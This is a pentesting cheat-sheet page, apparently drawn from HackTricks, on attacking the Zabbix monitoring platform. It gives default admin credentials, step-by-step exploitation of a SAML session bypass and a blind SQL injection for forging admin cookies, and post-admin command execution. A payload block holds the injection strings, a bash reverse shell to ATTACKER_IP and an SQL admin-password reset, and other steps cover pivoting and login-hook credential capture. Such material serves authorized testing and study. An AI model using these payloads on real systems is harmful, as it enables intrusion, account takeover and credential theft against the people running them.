# Zabbix

`network-services-pentesting/pentesting-web/zabbix.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/zabbix.md)

> Zabbix monitoring platform: default Admin:zabbix creds, an unsigned client-side session-field flaw (CVE-2022-23131 SAML auth bypass), a time-based blind SQLi in the server audit log (CVE-2024-22120) that enables offline admin-cookie forgery, and post-admin RCE via global scripts.

## Fire when you see (fingerprints)
- Web UI vhost like zabbix.example.tld; frontend at /zabbix (Apache pkg) or / (Nginx pkg)
- Server/trapper on TCP/10051 (ZBXD\x01 framed JSON), agent on TCP/10050
- zbx_session cookie = Base64 of compact JSON with sessionid/serverCheckResult/serverCheckTime/sign
- Login page branding; 30-second pause after five failed logins
- index_sso.php present (SAML enabled)
- /zabbix.php?action=dashboard.view


## Detection
- Try default superuser Admin:zabbix (prompt says to change after first login; often unchanged)
- Check whether built-in guest user was enabled (removed from Disabled group) for unauth monitoring access
- Decode zbx_session cookie and inspect JSON fields; look for session keys trusted without checkSign()
- For CVE-2022-23131: confirm SAML is enabled and index_sso.php reachable
- For CVE-2024-22120: verify an authenticated session, an accessible hostid, and an authorized scriptid exist (no audit row -> no timing signal)
- Account for 5-fail/30s lockout when interpreting login timing


## Exploitation
- CVE-2022-23131 (unsigned session): decode zbx_session, add "saml_data":{"username_attribute":"Admin"}, re-encode, request index_sso.php -> logged in as Admin (sign only checked when extracting sessionid)
- CVE-2024-22120 time-based blind SQLi: send ZBXD\x01-framed request="command" to TCP/10051 with sid/hostid/scriptid and clientip set to a SQL expression concatenated into the audit-log insert
- Leak global session_key: (select CASE WHEN (ascii(substr((select session_key from config),{pos},1))={ord}) THEN sleep({T_TRUE}) ELSE sleep({T_FALSE}) END)
- Leak admin sessionid from sessions table (userid=1 assumption lab-specific), then forge cookie offline: sign=HMAC_SHA256(session_key, compact-sorted JSON), zbx_session=Base64(JSON_with_sign)
- Post-admin RCE via global Script execution (Execute on agent/server/proxy) -> reverse shell as zabbix account
- DB-level password reset / login-hook credential capture (/usr/share/zabbix/index.php) as post-compromise techniques


## Escalation
- low-priv session -> SQLi leaks session_key + admin sessionid -> forged Admin cookie -> dashboard access
- Admin -> global script execution -> OS command execution on monitored systems (zabbix user)
- Shell -> SSH -N -L tunnel to loopback-only internal services (e.g. CI/CD TeamCity :8111) -> pivot
- Forged cookie reused while session remains valid


## Bypasses
- Signature only enforced on sessionid extraction, so other $_SESSION keys accept attacker data without the signing key
- guest access bypass when admin enabled guest (still permission-limited)
- CVSS vs NVD disagree on privilege prerequisite for CVE-2024-22120 — test actual role/host/script perms


## Payloads
```
{"request":"command","sid":"<low-priv-sessionid>","scriptid":"1","clientip":"' + (SQL_PAYLOAD) + '","hostid":"10084"}
(select CASE WHEN (ascii(substr((select session_key from config),{pos},1))={ord}) THEN sleep(10) ELSE sleep(1) END)
"saml_data":{"username_attribute":"Admin"}
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1'
UPDATE users SET passwd='$2a$10$...' WHERE username='Admin';
```


## Tools
- pwntools / raw socket (build ZBXD\x01 + 8-byte LE length + UTF-8 JSON)
- requests
- CVE-2024-22120-RCE PoC toolkit (--ip --port 10051 --sid --hostid --admin-sid)


## Notes
- CVE-2022-23131 fixed in 6.0.0beta2/5.4.9/5.0.19/4.0.37; CVE-2024-22120 affects 6.0.0-6.0.27/6.4.0-6.4.12/7.0 prereleases, fixed 6.0.28rc1/6.4.13rc1/7.0.0beta2
- Wire format to 10051: ZBXD\x01 + 8-byte little-endian length + JSON body; session_key/sessionid are 32 hex chars
- Zabbix 7.0 sets EnableGlobalScripts=0 by default; agent exec needs AllowKey=system.run[...]
- DB password-reset and index.php login hook are destructive/intrusive post-compromise — authorization + restore required


## Related
- tunneling-and-port-forwarding.md
- teamcity-security (build-permission boundary)
- pentesting-dns (unrelated)

